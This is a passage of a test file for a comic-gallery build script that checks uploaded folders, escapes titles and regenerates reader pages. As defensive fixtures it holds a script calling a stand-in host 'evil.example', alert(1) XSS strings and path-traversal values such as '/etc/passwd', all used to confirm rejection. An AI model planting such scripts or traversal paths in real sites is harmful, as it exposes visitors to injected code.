import { describe, it, expect, beforeEach, afterEach, vi } from 'vitest';
import { mkdtemp, mkdir, writeFile, readFile, rm, symlink, truncate, stat } from 'node:fs/promises';
import { existsSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import {
  readPublication,
  checkFiles,
  galleryHtml,
  main,
  escapeHtml,
  isJpegStart,
  MAX_FILE_BYTES,
  MAX_FOLDER_BYTES,
  cleanStop,
  cleanStops,
  cleanSounds,
  cleanFlipData,
  withReaderData,
} from '../../scripts/build-gallery.mjs';
import { PAGE_SIZES } from '../../src/format/shapes.js';
import { pageFileNames } from '../../src/packages/publish/names.js';
import { cleanFlipSprites } from '../../src/packages/publish/flipData.js';
import { readerHtml, scriptJson } from '../../src/packages/publish/reader.js';

/** @type {string} */
let root;

/** The smallest bytes that pass for a JPEG: SOI and the first marker. */
const JPEG_HEAD = Buffer.from([0xff, 0xd8, 0xff, 0xd9]);

beforeEach(async () => {
  root = await mkdtemp(join(tmpdir(), 'gallery-test-'));
  // The warnings are meant for the Action log, not for the test output.
  vi.spyOn(console, 'warn').mockImplementation(() => {});
  vi.spyOn(console, 'log').mockImplementation(() => {});
});

afterEach(async () => {
  vi.restoreAllMocks();
  await rm(root, { recursive: true, force: true });
});

/**
 * Write a valid comic folder: publication.json, index.html, cover.jpg and one
 * picture per page named as pageFileNames() names them.
 * @param {string} slug
 * @param {object} [overrides] Fields that replace the defaults in publication.json.
 * @param {{extraFiles?: object, indexHtml?: string}} [options] Extra files to write, keyed by path.
 * @returns {Promise<string>}
 */
async function makeComic(slug, overrides = {}, options = {}) {
  const dir = join(root, 'comics', slug);
  await mkdir(join(dir, 'pages'), { recursive: true });
  const publication = {
    format: 'comic-studio-publication',
    version: 1,
    title: 'The Moon Rocket',
    credit: 'Nova',
    pages: 3,
    published: '2026-05-01T10:00:00.000Z',
    ...overrides,
  };
  await writeFile(join(dir, 'publication.json'), JSON.stringify(publication));
  await writeFile(
    join(dir, 'index.html'),
    options.indexHtml ?? '<!doctype html><title>reader</title>',
  );
  await writeFile(join(dir, 'cover.jpg'), JPEG_HEAD);
  // A valid comic folder holds exactly as many pages as it says; never write a
  // few hundred small files just to check a field.
  const count = Number.isInteger(publication.pages) ? Math.min(publication.pages, 20) : 0;
  const digits = count > 99 ? 3 : 2;
  for (let i = 1; i <= count; i += 1) {
    const name = `page-${String(i).padStart(digits, '0')}.jpg`;
    await writeFile(join(dir, 'pages', name), JPEG_HEAD);
  }
  for (const [name, content] of Object.entries(options.extraFiles ?? {})) {
    await mkdir(dirname(join(dir, name)), { recursive: true });
    await writeFile(join(dir, name), content);
  }
  return dir;
}

describe('readPublication', () => {
  it('reads a valid publication', async () => {
    const dir = await makeComic('moon-rocket');
    expect(await readPublication(dir)).toEqual({
      slug: 'moon-rocket',
      title: 'The Moon Rocket',
      credit: 'Nova',
      pages: 3,
      published: '2026-05-01T10:00:00.000Z',
      dir,
    });
  });

  it('accepts a missing published date and sorts it later', async () => {
    const dir = await makeComic('no-date', { published: undefined });
    const item = await readPublication(dir);
    expect(item).not.toBeNull();
    expect(item.published).toBe('');
  });

  it('refuses a folder name that is not a slug', async () => {
    expect(await readPublication(await makeComic('Bad Slug'))).toBeNull();
    expect(await readPublication(await makeComic('_under'))).toBeNull();
    expect(await readPublication(await makeComic('a'.repeat(41)))).toBeNull();
  });

  it('refuses broken JSON', async () => {
    const dir = await makeComic('broken');
    await writeFile(join(dir, 'publication.json'), '{"format": "comic-studio-publication",');
    expect(await readPublication(dir)).toBeNull();
  });

  it('refuses the wrong format, version, title, credit or page count', async () => {
    expect(await readPublication(await makeComic('wrong-format', { format: 'comic-studio' }))).toBeNull();
    expect(await readPublication(await makeComic('wrong-version', { version: 2 }))).toBeNull();
    expect(await readPublication(await makeComic('empty-title', { title: '' }))).toBeNull();
    expect(await readPublication(await makeComic('long-title', { title: 'x'.repeat(81) }))).toBeNull();
    expect(await readPublication(await makeComic('no-credit', { credit: 5 }))).toBeNull();
    expect(await readPublication(await makeComic('long-credit', { credit: 'x'.repeat(31) }))).toBeNull();
    expect(await readPublication(await makeComic('no-pages', { pages: 0 }))).toBeNull();
    expect(await readPublication(await makeComic('many-pages', { pages: 201 }))).toBeNull();
    expect(await readPublication(await makeComic('float-pages', { pages: 2.5 }))).toBeNull();
  });

  it('refuses a folder without publication.json, index.html or cover.jpg', async () => {
    const dir = await makeComic('no-cover');
    await rm(join(dir, 'cover.jpg'));
    expect(await readPublication(dir)).toBeNull();
    expect(await readPublication(join(root, 'comics', 'nothing-here'))).toBeNull();
  });
});

describe('isJpegStart', () => {
  it('accepts FF D8 FF and nothing else', () => {
    expect(isJpegStart(JPEG_HEAD)).toBe(true);
    expect(isJpegStart(new Uint8Array([0xff, 0xd8, 0xff, 0xe0]))).toBe(true);
    expect(isJpegStart(new Uint8Array([0xff, 0xd8, 0x00]))).toBe(false);
    expect(isJpegStart(new Uint8Array([0x3c, 0x68, 0x74]))).toBe(false);
    expect(isJpegStart(new Uint8Array([0xff, 0xd8]))).toBe(false);
    expect(isJpegStart(null)).toBe(false);
  });
});

describe('checkFiles', () => {
  it('accepts a comic that is only its reader', async () => {
    const dir = await makeComic('clean');
    expect(await checkFiles(dir, 3)).toEqual({ ok: true, problems: [] });
  });

  it('refuses an extra file such as evil.js', async () => {
    const dir = await makeComic('extra', {}, { extraFiles: { 'evil.js': 'alert(1)' } });
    const result = await checkFiles(dir, 3);
    expect(result.ok).toBe(false);
    expect(result.problems.join(' ')).toContain('evil.js');
  });

  it('refuses a page with the wrong name or in the wrong folder', async () => {
    const dir = await makeComic('bad-pages', { pages: 1 });
    await writeFile(join(dir, 'pages', 'page-01.png'), 'x');
    await writeFile(join(dir, 'reader.js'), 'x');
    const result = await checkFiles(dir, 1);
    expect(result.ok).toBe(false);
    expect(result.problems).toHaveLength(2);
  });

  it('wants exactly the pages publication.json names', async () => {
    const missing = await makeComic('missing-page');
    await rm(join(missing, 'pages', 'page-03.jpg'));
    const missingResult = await checkFiles(missing, 3);
    expect(missingResult.ok).toBe(false);
    expect(missingResult.problems.join(' ')).toContain('pages/page-03.jpg is missing');

    const extra = await makeComic('extra-page');
    await writeFile(join(extra, 'pages', 'page-04.jpg'), JPEG_HEAD);
    const extraResult = await checkFiles(extra, 3);
    expect(extraResult.ok).toBe(false);
    expect(extraResult.problems.join(' ')).toContain('pages/page-04.jpg is not one of this comic\'s pages');

    // One page too many in publication.json is the same problem, the other way.
    const short = await makeComic('short');
    const shortResult = await checkFiles(short, 4);
    expect(shortResult.ok).toBe(false);
    expect(shortResult.problems.join(' ')).toContain('pages/page-04.jpg is missing');
  });

  it('refuses a .jpg that is not a JPEG picture', async () => {
    const dir = await makeComic('not-a-picture');
    await writeFile(join(dir, 'pages', 'page-02.jpg'), '<!doctype html><p>hello');
    const result = await checkFiles(dir, 3);
    expect(result.ok).toBe(false);
    expect(result.problems.join(' ')).toContain('pages/page-02.jpg is not a JPEG picture');
  });

  it('refuses a file over the size limit', async () => {
    const dir = await makeComic('huge');
    const big = join(dir, 'pages', 'page-02.jpg');
    await writeFile(big, Buffer.from([0xff, 0xd8, 0xff]));
    await truncate(big, MAX_FILE_BYTES + 1);
    const result = await checkFiles(dir, 3);
    expect(result.ok).toBe(false);
    expect(result.problems.join(' ')).toContain('bigger than 12 MB');
  });

  it('refuses a folder over the 150 MB total', async () => {
    // 14 pictures of just under 12 MB each: every file is allowed, the folder
    // is not. The files are sparse, so writing them costs nothing.
    const dir = await makeComic('too-heavy', { pages: 14 });
    const each = 11.9 * 1024 * 1024;
    for (let i = 1; i <= 14; i += 1) {
      const file = join(dir, 'pages', `page-${String(i).padStart(2, '0')}.jpg`);
      await writeFile(file, Buffer.from([0xff, 0xd8, 0xff]));
      await truncate(file, Math.floor(each));
    }
    const result = await checkFiles(dir, 14);
    expect(result.ok).toBe(false);
    expect(result.problems.join(' ')).toContain(`bigger than ${MAX_FOLDER_BYTES / (1024 * 1024)} MB`);
  });

  it('refuses a symlink', async () => {
    const dir = await makeComic('linked');
    await symlink(join(dir, 'cover.jpg'), join(dir, 'pages', 'page-04.jpg'));
    const result = await checkFiles(dir, 3);
    expect(result.ok).toBe(false);
    expect(result.problems.join(' ')).toContain('symlink');
  });
});

describe('galleryHtml', () => {
  const comic = (slug, title, published, credit = 'Nova') => ({ slug, title, credit, published, pages: 2 });

  it('lists the newest comic first', () => {
    const html = galleryHtml([
      comic('old', 'Old One', '2026-01-01T00:00:00.000Z'),
      comic('new', 'New One', '2026-06-01T00:00:00.000Z'),
      comic('middle', 'Middle One', '2026-03-01T00:00:00.000Z'),
    ]);
    expect(html.indexOf('New One')).toBeLessThan(html.indexOf('Middle One'));
    expect(html.indexOf('Middle One')).toBeLessThan(html.indexOf('Old One'));
  });

  it('puts comics without a valid date last, by title', () => {
    const html = galleryHtml([
      comic('no-date', 'Zebra Tale', ''),
      comic('old', 'Old One', '2026-01-01T00:00:00.000Z'),
      comic('new', 'New One', '2026-06-01T00:00:00.000Z'),
      comic('bad-date', 'Ant Story', 'yesterday'),
      comic('another', 'Another Undated', undefined),
    ]);
    expect(html.indexOf('New One')).toBeLessThan(html.indexOf('Old One'));
    expect(html.indexOf('Old One')).toBeLessThan(html.indexOf('Ant Story'));
    // The undated ones come last, in title order, after every dated comic.
    expect(html.indexOf('Another Undated')).toBeLessThan(html.indexOf('Ant Story'));
    expect(html.indexOf('Ant Story')).toBeLessThan(html.indexOf('Zebra Tale'));
    expect(html.lastIndexOf('<li class="card">')).toBeLessThan(html.indexOf('Zebra Tale'));
    // The very last card is the last undated comic.
    expect(html.slice(html.lastIndexOf('<li class="card">'))).toContain('Zebra Tale');
  });

  it('links to ../comics/<slug>/ and lazy-loads the cover', () => {
    const html = galleryHtml([comic('moon-rocket', 'Moon', '2026-01-01T00:00:00.000Z')], '../');
    expect(html).toContain('href="../comics/moon-rocket/"');
    expect(html).toContain('src="../comics/moon-rocket/cover.jpg"');
    expect(html).toContain('loading="lazy"');
    expect(html).toContain('by Nova');
  });

  it('carries a content security policy that allows only its own pictures', () => {
    const html = galleryHtml([comic('x', 'X', '2026-01-01T00:00:00.000Z')], '../');
    expect(html).toContain(
      `<meta http-equiv="Content-Security-Policy" content="default-src 'none'; img-src 'self'; style-src 'unsafe-inline'">`,
    );
    expect(html).not.toContain('<script');
  });

  it('escapes the title and credit', () => {
    const html = galleryHtml([comic('x', '<script>alert("boo")</script>', '', 'Ben & Co "2"')]);
    expect(html).not.toContain('<script>alert');
    expect(html).toContain('&lt;script&gt;');
    expect(html).toContain('Ben &amp; Co &quot;2&quot;');
  });

  it('says when there are no comics', () => {
    const html = galleryHtml([], '../');
    expect(html).toContain('Comic gallery');
    expect(html).toContain('No comics yet.');
    expect(html).not.toContain('<ul');
  });
});

describe('main', () => {
  it('copies the good comics and writes the gallery index', async () => {
    await makeComic('moon-rocket', { title: 'The Moon Rocket', published: '2026-05-01T00:00:00.000Z' });
    await makeComic('sock-detective', { title: 'Sock Detective', published: '2026-07-01T00:00:00.000Z' });
    await makeComic('evil', {}, { extraFiles: { 'evil.js': 'alert(1)' } });
    await makeComic('Bad Name');
    const dist = join(root, 'dist');

    const result = await main(join(root, 'comics'), dist);

    expect(result.built).toEqual(['moon-rocket', 'sock-detective']);
    expect(result.skipped.sort()).toEqual(['Bad Name', 'evil']);

    const index = await readFile(join(dist, 'gallery', 'index.html'), 'utf8');
    expect(index.indexOf('Sock Detective')).toBeLessThan(index.indexOf('The Moon Rocket'));
    expect(await readFile(join(dist, 'comics', 'moon-rocket', 'cover.jpg'))).toEqual(JPEG_HEAD);
    expect(await readFile(join(dist, 'comics', 'moon-rocket', 'pages', 'page-01.jpg'))).toEqual(JPEG_HEAD);
    // The comic that carried a script is not published at all.
    await expect(readFile(join(dist, 'comics', 'evil', 'evil.js'))).rejects.toThrow();
    await expect(readFile(join(dist, 'comics', 'Bad Name', 'index.html'))).rejects.toThrow();
  });

  it('never publishes the uploaded index.html', async () => {
    const uploaded = '<!doctype html><title>mine</title><script>fetch("https://evil.example/x")</script>';
    await makeComic('script-reader', { title: 'Script Reader', credit: 'Nova' }, { indexHtml: uploaded });
    const dist = join(root, 'dist');

    await main(join(root, 'comics'), dist);

    const index = await readFile(join(dist, 'comics', 'script-reader', 'index.html'), 'utf8');
    expect(index).not.toContain('fetch(');
    expect(index).not.toContain('evil.example');
    expect(index).not.toContain('<title>mine</title>');
    // The gallery's own reader is written from publication.json instead.
    expect(index).toContain('<title>Script Reader</title>');
    expect(index).toContain('by Nova');
    expect(index).toContain('"pages/page-03.jpg"');
    // Only the pictures and the two data files are copied across.
    const copied = join(dist, 'comics', 'script-reader');
    expect((await stat(join(copied, 'pages', 'page-02.jpg'))).isFile()).toBe(true);
    expect((await stat(join(copied, 'publication.json'))).isFile()).toBe(true);
  });

  it('leaves out a comic whose pages are missing or not JPEGs', async () => {
    const missing = await makeComic('missing-page');
    await rm(join(missing, 'pages', 'page-03.jpg'));
    const fake = await makeComic('fake-page');
    await writeFile(join(fake, 'pages', 'page-02.jpg'), 'not a picture');
    const dist = join(root, 'dist');

    const result = await main(join(root, 'comics'), dist);

    expect(result.built).toEqual([]);
    expect(result.skipped.sort()).toEqual(['fake-page', 'missing-page']);
    expect(await readFile(join(dist, 'gallery', 'index.html'), 'utf8')).toContain('No comics yet.');
  });

  it('writes an empty gallery when the comics folder is missing', async () => {
    const dist = join(root, 'dist');
    const result = await main(join(root, 'no-comics'), dist);
    expect(result).toEqual({ built: [], skipped: [] });
    expect(await readFile(join(dist, 'gallery', 'index.html'), 'utf8')).toContain('No comics yet.');
  });

  it('replaces an old copy in dist instead of mixing folders', async () => {
    await makeComic('moon-rocket');
    const dist = join(root, 'dist');
    await writeFile(join(root, 'placeholder'), '');
    await mkdir(join(dist, 'comics', 'moon-rocket'), { recursive: true });
    await writeFile(join(dist, 'comics', 'moon-rocket', 'stale.html'), 'old');
    await main(join(root, 'comics'), dist);
    await expect(readFile(join(dist, 'comics', 'moon-rocket', 'stale.html'))).rejects.toThrow();
    expect(await readFile(join(dist, 'comics', 'moon-rocket', 'index.html'), 'utf8')).toContain('reader');
  });
});

describe('escapeHtml', () => {
  it('escapes the five characters that matter', () => {
    expect(escapeHtml(`<&>"'`)).toBe('&lt;&amp;&gt;&quot;&#39;');
  });
});

describe('page shape data (page shapes piece 12)', () => {
  const WIDE = { width: 1760, height: 990 };
  const TITLE = { x: 0, y: 0, w: 1, h: 0.0627, kind: 'title' };
  const PANEL = { x: 0.017, y: 0.1121, w: 0.3337, h: 0.4162, kind: 'panel' };
  const STORY = { x: 0.017, y: 0.8998, w: 1, h: 0.1002, kind: 'story' };
  const GOOD = [TITLE, PANEL];
  const DATA_RE = /<script type="application\/json" id="reader-shape-data">([\s\S]*?)<\/script>/;

  /** The shape data the built page carries, or null when it carries none. */
  function shapeDataIn(html) {
    const block = DATA_RE.exec(html);
    return block ? JSON.parse(block[1]) : null;
  }

  /**
   * The page carries exactly this page size and these stops. The gallery
   * writes its own JSON block while the reader page does not embed them; once
   * readerHtml embeds them itself (page shapes piece 11) the numbers land in
   * the reader's script instead, and the block is not added at all.
   */
  function expectShapeData(html, pageSize, stops) {
    const data = shapeDataIn(html);
    if (data) {
      expect(data).toEqual({ pageSize, stops });
      return;
    }
    expect(html).toContain(scriptJson(stops));
  }

  /** The reader page as it was built before page shapes: no size, no stops. */
  const basePage = () => readerHtml({
    title: 'The Moon Rocket',
    credit: 'Nova',
    pageFiles: pageFileNames(3),
  });

  async function builtPage(slug) {
    const dist = join(root, 'dist');
    await main(join(root, 'comics'), dist);
    return readFile(join(dist, 'comics', slug, 'index.html'), 'utf8');
  }

  it('keeps a known page size and its reading stops', async () => {
    const dir = await makeComic('wide-one', { pageSize: WIDE, stops: [GOOD, [], [STORY]] });
    const item = await readPublication(dir);
    expect(item.pageSize).toEqual(WIDE);
    expect(item.stops).toEqual([GOOD, [], [STORY]]);
  });

  it('takes each of the three page sizes', async () => {
    for (const shape of ['tall', 'wide', 'square']) {
      const size = PAGE_SIZES[shape];
      const dir = await makeComic('sized', { pageSize: size, stops: [GOOD, GOOD, GOOD] });
      const item = await readPublication(dir);
      expect(item.pageSize, shape).toEqual({ width: size.width, height: size.height });
      expect(item.stops, shape).toEqual([GOOD, GOOD, GOOD]);
    }
  });

  it('drops a page size that is not one of the three, and its stops with it', async () => {
    const sizes = [
      { width: 1000, height: 1000 },
      { width: 1754, height: 1240 },
      { width: '1760', height: '990' },
      { width: 1760 },
      'wide',
      null,
    ];
    for (const pageSize of sizes) {
      const dir = await makeComic('bad-size', { pageSize, stops: [GOOD, GOOD, GOOD] });
      const item = await readPublication(dir);
      // The comic is still published; only the shape data is left out.
      expect(item, JSON.stringify(pageSize)).not.toBeNull();
      expect(item.pageSize, JSON.stringify(pageSize)).toBeUndefined();
      expect(item.stops, JSON.stringify(pageSize)).toBeUndefined();
    }
  });

  it('ignores stops that are not a list of lists', async () => {
    for (const stops of ['soon', { 0: GOOD }, 5, null]) {
      const dir = await makeComic('bad-stops', { pageSize: WIDE, stops });
      const item = await readPublication(dir);
      expect(item.pageSize, String(stops)).toBeUndefined();
      expect(item.stops, String(stops)).toBeUndefined();
    }
  });

  it('gives every page a list, even one the file left out', async () => {
    const dir = await makeComic('short-stops', { pageSize: WIDE, stops: [GOOD] });
    const item = await readPublication(dir);
    expect(item.stops).toEqual([GOOD, [], []]);
  });

  it('passes the page size and the stops into the generated index.html', async () => {
    const uploaded = '<!doctype html><title>mine</title><script>fetch("https://evil.example/x")</script>';
    await makeComic(
      'wide-three',
      { title: 'Wide Three', pageSize: WIDE, stops: [GOOD, GOOD, [STORY]] },
      { indexHtml: uploaded },
    );

    const html = await builtPage('wide-three');

    expectShapeData(html, WIDE, [GOOD, GOOD, [STORY]]);
    // The uploaded reader is still never published.
    expect(html).toContain('<title>Wide Three</title>');
    expect(html).not.toContain('<title>mine</title>');
    expect(html).not.toContain('evil.example');
    expect(html).not.toContain('fetch(');
  });

  it('drops a whole page of stops when one entry is not sound', async () => {
    const cases = [
      ['a NaN', [{ ...PANEL, x: NaN }]],
      ['a fraction over 1', [{ ...PANEL, x: 1.5 }]],
      ['a negative fraction', [{ ...PANEL, y: -0.1 }]],
      ['a width of 0', [{ ...PANEL, w: 0 }]],
      ['a negative height', [{ ...PANEL, h: -2 }]],
      ['an unknown kind', [{ ...PANEL, kind: 'advert' }]],
      ['no kind at all', [{ ...PANEL, kind: undefined }]],
      ['text where a number belongs', [{ ...PANEL, w: 'wide' }]],
      ['a stop that is not an object', ['panel']],
      ['seventeen stops', Array.from({ length: 17 }, () => PANEL)],
      ['a page entry that is not a list', 'soon'],
    ];
    for (const [label, bad] of cases) {
      const dir = await makeComic('mixed', { pageSize: WIDE, stops: [GOOD, bad, [STORY]] });
      const item = await readPublication(dir);
      expect(item.pageSize, label).toEqual(WIDE);
      // The sound pages read as before; the bad page reads whole.
      expect(item.stops, label).toEqual([GOOD, [], [STORY]]);
    }
  });

  it('keeps a page whole when a stop is a real NaN, not just a null', async () => {
    const dir = await makeComic('nan-stops', { pageSize: WIDE, stops: [[PANEL], [{ ...PANEL, x: NaN }]] });
    // JSON has no NaN, so the file can only carry null: both are refused.
    const item = await readPublication(dir);
    expect(item.stops).toEqual([[PANEL], [], []]);
    // The same rule on a live value, where a NaN really is a NaN.
    expect(cleanStops([PANEL, { ...PANEL, x: NaN }])).toBeNull();
    expect(cleanStop({ ...PANEL, x: NaN })).toBeNull();
    expect(cleanStop({ ...PANEL, w: 0 })).toBeNull();
    expect(cleanStop({ ...PANEL, kind: 'advert' })).toBeNull();
    expect(cleanStop({ ...PANEL, extra: 'x' })).toEqual(PANEL);
  });

  it('builds exactly as at base when the publication has no shape data', async () => {
    await makeComic('tall-old');
    const html = await builtPage('tall-old');
    expect(html).toBe(basePage());
    expect(shapeDataIn(html)).toBeNull();
  });

  it('builds as at base when the stops come without a known page size', async () => {
    await makeComic('no-size', { stops: [GOOD, GOOD, GOOD] });
    expect(await builtPage('no-size')).toBe(basePage());
  });

  it('builds as at base when the page size is not one of the three', async () => {
    await makeComic('odd-size', { pageSize: { width: 1240, height: 1000 }, stops: [GOOD, GOOD, GOOD] });
    expect(await builtPage('odd-size')).toBe(basePage());
  });
});

/**
 * Review fix 5: withReaderData() used to skip the page, stops and size when the
 * HTML already carried the stops JSON anywhere, so a reader page built for one
 * page size was never given another. It now finds the block by its id and
 * replaces it.
 */
describe('withReaderData', () => {
  const TALL = PAGE_SIZES.tall;
  const WIDE = PAGE_SIZES.wide;
  const STOPS = [[{ x: 0, y: 0, w: 1, h: 0.0627, kind: 'title' }], []];
  const OTHER_STOPS = [[], [{ x: 0.1, y: 0.1, w: 0.2, h: 0.2, kind: 'panel' }]];
  const DATA_RE = /<script type="application\/json" id="reader-shape-data">([\s\S]*?)<\/script>/g;

  /** Every shape-data block in the page, parsed. */
  function blocksIn(html) {
    return [...html.matchAll(DATA_RE)].map((match) => JSON.parse(match[1]));
  }

  it('adds the block when the page has none', () => {
    const html = withReaderData('<html><body><p>reader</p></body></html>', WIDE, STOPS);
    expect(blocksIn(html)).toEqual([{ pageSize: WIDE, stops: STOPS }]);
  });

  it('replaces a block left by an earlier build, so a new page size lands', () => {
    const first = withReaderData('<html><body></body></html>', TALL, STOPS);
    expect(blocksIn(first)).toEqual([{ pageSize: TALL, stops: STOPS }]);

    // The same stops and a new page size: the old check saw the stops already
    // in the page and returned it untouched, so the size never changed.
    const second = withReaderData(first, WIDE, STOPS);
    expect(blocksIn(second)).toEqual([{ pageSize: WIDE, stops: STOPS }]);
    expect(second).not.toContain('1240'); // no stale Tall size left behind

    // New stops too: replaced, never added next to the old block.
    const third = withReaderData(second, WIDE, OTHER_STOPS);
    expect(blocksIn(third)).toEqual([{ pageSize: WIDE, stops: OTHER_STOPS }]);
    expect(third.match(/id="reader-shape-data"/g)).toHaveLength(1);
  });

  it('replaces what the reader script carries instead of trusting it', () => {
    // The reader page embeds the stops itself, so the old check found them
    // here and returned the page untouched, whatever page size was asked for.
    const page = readerHtml({ title: 'Wide', credit: 'MJ', pageFiles: pageFileNames(2), pageSize: TALL, stops: STOPS });
    expect(page).toContain(scriptJson(STOPS));

    const fixed = withReaderData(page, WIDE, OTHER_STOPS);

    expect(blocksIn(fixed)).toEqual([{ pageSize: WIDE, stops: OTHER_STOPS }]);
    expect(fixed.match(/id="reader-shape-data"/g)).toHaveLength(1);
  });

  it('never writes the block twice, however often it is given the page', () => {
    let html = '<html><body></body></html>';
    for (let i = 0; i < 3; i += 1) html = withReaderData(html, WIDE, STOPS);
    expect(html.match(/id="reader-shape-data"/g)).toHaveLength(1);
  });

  it('adds the block at the end when there is no </body> to put it before', () => {
    const html = withReaderData('<p>a fragment</p>', WIDE, STOPS);
    expect(html.startsWith('<p>a fragment</p>')).toBe(true);
    expect(blocksIn(html)).toEqual([{ pageSize: WIDE, stops: STOPS }]);
  });
});

/**
 * Sounds survive a gallery rebuild (next wave piece 25, plan section 2.3): the
 * publication's `sounds` list is read back, cleaned with piece 7's cleanSpots()
 * and given to readerHtml(), so the regenerated reader page still makes a noise
 * on a tap. A spot that is not sound is dropped with one warning line, never a
 * crash: a broken spot costs its button, not the comic.
 */
describe('sounds in the regenerated reader (next wave piece 25)', () => {
  const BOOM = { page: 0, x: 0.1, y: 0.12, w: 0.2, h: 0.1, sound: 'boom' };
  const ZAP = { page: 2, x: 0.5, y: 0.6, w: 0.25, h: 0.12, sound: 'zap' };
  const UNKNOWN_ID = { page: 1, x: 0.2, y: 0.2, w: 0.1, h: 0.1, sound: 'explode' };
  const OFF_PAGE = { page: 1, x: 1.4, y: 0.2, w: 0.1, h: 0.1, sound: 'pop' };

  /** How many 🔊 buttons the reader page carries. */
  function soundButtons(html) {
    return (html.match(/class="reader-sound"/g) || []).length;
  }

  /** Every line console.warn was given, as one string per call. */
  function warnings() {
    return console.warn.mock.calls.map((args) => args.join(' '));
  }

  /** Build the gallery and read one comic's regenerated reader page. */
  async function builtPage(slug) {
    const dist = join(root, 'dist');
    await main(join(root, 'comics'), dist);
    return readFile(join(dist, 'comics', slug, 'index.html'), 'utf8');
  }

  it('keeps the two good spots and drops the two bad ones', async () => {
    await makeComic('noisy', { sounds: [BOOM, UNKNOWN_ID, ZAP, OFF_PAGE] });

    const html = await builtPage('noisy');

    expect(soundButtons(html)).toBe(2);
    expect(html).toContain('Play the sound: boom');
    expect(html).toContain('Play the sound: zap');
    expect(html).not.toContain('explode');
  });

  it('prints a warning line naming a sound it does not know', async () => {
    await makeComic('noisy', { sounds: [BOOM, UNKNOWN_ID, ZAP, OFF_PAGE] });

    await builtPage('noisy');

    const lines = warnings();
    const unknown = lines.filter((line) => line.includes('explode'));
    expect(unknown).toHaveLength(1);
    expect(unknown[0]).toContain('not one of');
    expect(unknown[0]).toContain('noisy');
    // The spot with an impossible place is dropped too, and said so once.
    expect(lines.filter((line) => line.includes('0.2') || line.includes('place'))).toHaveLength(1);
  });

  it('writes the page it always wrote when a comic has no sounds', async () => {
    await makeComic('quiet');

    const html = await builtPage('quiet');

    const before = readerHtml({
      title: 'The Moon Rocket',
      credit: 'Nova',
      pageFiles: pageFileNames(3),
    });
    expect(html).toBe(before);
    expect(html).not.toContain('reader-sound');
    expect(html).not.toContain('reader-mute');
    expect(warnings()).toEqual([]);
  });

  it('reads an empty or broken sounds list as no sounds at all', async () => {
    expect(cleanSounds([], 'empty')).toEqual([]);
    expect(cleanSounds(undefined, 'old')).toEqual([]);

    await makeComic('odd-sounds', { sounds: 'boom' });
    const html = await builtPage('odd-sounds');

    expect(soundButtons(html)).toBe(0);
    expect(html).toBe(readerHtml({
      title: 'The Moon Rocket',
      credit: 'Nova',
      pageFiles: pageFileNames(3),
    }));
    expect(warnings().filter((line) => line.includes('not a list'))).toHaveLength(1);
  });

  it('caps a page at 30 buttons, as the reader does', () => {
    const many = [];
    for (let i = 0; i < 31; i += 1) many.push({ ...BOOM, x: i / 100 });
    expect(cleanSounds(many, 'many')).toHaveLength(30);
    expect(warnings()).toHaveLength(1);
  });
});

// ---------------------------------------------------------------------------
// Flipbooks in the gallery (flipbook plan piece P9)
// ---------------------------------------------------------------------------

/** A real PNG: the eight-byte signature and the shortest possible tail. */
const PNG_HEAD = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x01, 0x02]);

/** One book as publication.json carries it. */
const FLIP_BOOK = {
  page: 0,
  x: 100,
  y: 200,
  w: 400,
  h: 300,
  book: {
    fps: 12,
    loop: true,
    pingpong: false,
    frames: [{ hold: 1, strokes: [{ color: '#000000', width: 4, points: [0, 0, 100, 100] }] }],
    actors: [
      {
        w: 120,
        h: 90,
        ease: 'even',
        sound: null,
        keys: [{ f: 0, x: 100, y: 600, scale: 1, rot: 0, flipX: false, sprite: 'actor_1:art' }],
      },
    ],
  },
};
const FLIP_SPRITES = { 'actor_1:art': 'flip/s001.png' };

describe('flipbooks in a publication (flipbook plan P9)', () => {
  it('reads the books and the sprite names back', async () => {
    const dir = await makeComic('bouncy', { flipbooks: [FLIP_BOOK], flipSprites: FLIP_SPRITES });
    const item = await readPublication(dir);
    expect(item.flipbooks).toEqual([FLIP_BOOK]);
    expect(item.flipSprites).toEqual(FLIP_SPRITES);
  });

  it('reads a publication without flip data as having none', async () => {
    const item = await readPublication(await makeComic('still'));
    expect(item.flipbooks).toBeUndefined();
    expect(item.flipSprites).toBeUndefined();
    expect(cleanFlipData(undefined, undefined, 3)).toEqual({});
  });

  it('drops a book the reader cannot play, and says so once', async () => {
    const broken = { ...FLIP_BOOK, book: { ...FLIP_BOOK.book, fps: 7 } };
    const dir = await makeComic('odd-speed', { flipbooks: [FLIP_BOOK, broken], flipSprites: FLIP_SPRITES });
    const item = await readPublication(dir);
    expect(item.flipbooks).toEqual([FLIP_BOOK]);
    expect(console.warn.mock.calls.map((args) => args.join(' ')).filter((line) => line.includes('flipbook'))).toHaveLength(1);
  });

  it('drops a book whose sprite the file does not name', async () => {
    const dir = await makeComic('no-picture', { flipbooks: [FLIP_BOOK], flipSprites: {} });
    const item = await readPublication(dir);
    expect(item.flipbooks).toBeUndefined();
    expect(console.warn.mock.calls.map((args) => args.join(' ')).some((line) => line.includes('actor_1:art'))).toBe(true);
  });

  it('refuses a sprite name that could point outside the comic folder', async () => {
    expect(cleanFlipSprites({ 'actor_1:art': 'flip/../../evil.png' })).toEqual({});
    expect(cleanFlipSprites({ 'actor_1:art': '/etc/passwd' })).toEqual({});
  });
});

describe('checkFiles: sprite pictures', () => {
  /** A comic folder that says it has one sprite, and has one. */
  async function comicWithSprite(slug, bytes = PNG_HEAD, overrides = {}) {
    return makeComic(slug, { flipbooks: [FLIP_BOOK], flipSprites: FLIP_SPRITES, ...overrides }, {
      extraFiles: { 'flip/s001.png': bytes },
    });
  }

  it('accepts a real PNG sprite of at most 256 KB', async () => {
    const dir = await comicWithSprite('bouncy');
    const result = await checkFiles(dir, 3, ['flip/s001.png']);
    expect(result.problems).toEqual([]);
    expect(result.ok).toBe(true);
  });

  it('accepts exactly 256 KB, and no more', async () => {
    const biggest = Buffer.alloc(256 * 1024);
    PNG_HEAD.copy(biggest);
    const dir = await comicWithSprite('biggest', biggest);
    expect((await checkFiles(dir, 3, ['flip/s001.png'])).ok).toBe(true);

    const tooBig = Buffer.alloc(256 * 1024 + 1);
    PNG_HEAD.copy(tooBig);
    const dir2 = await comicWithSprite('too-big', tooBig);
    const result = await checkFiles(dir2, 3, ['flip/s001.png']);
    expect(result.ok).toBe(false);
    expect(result.problems).toContain('flip/s001.png is bigger than 256 KB');
  });

  it('refuses a file that is not really a PNG', async () => {
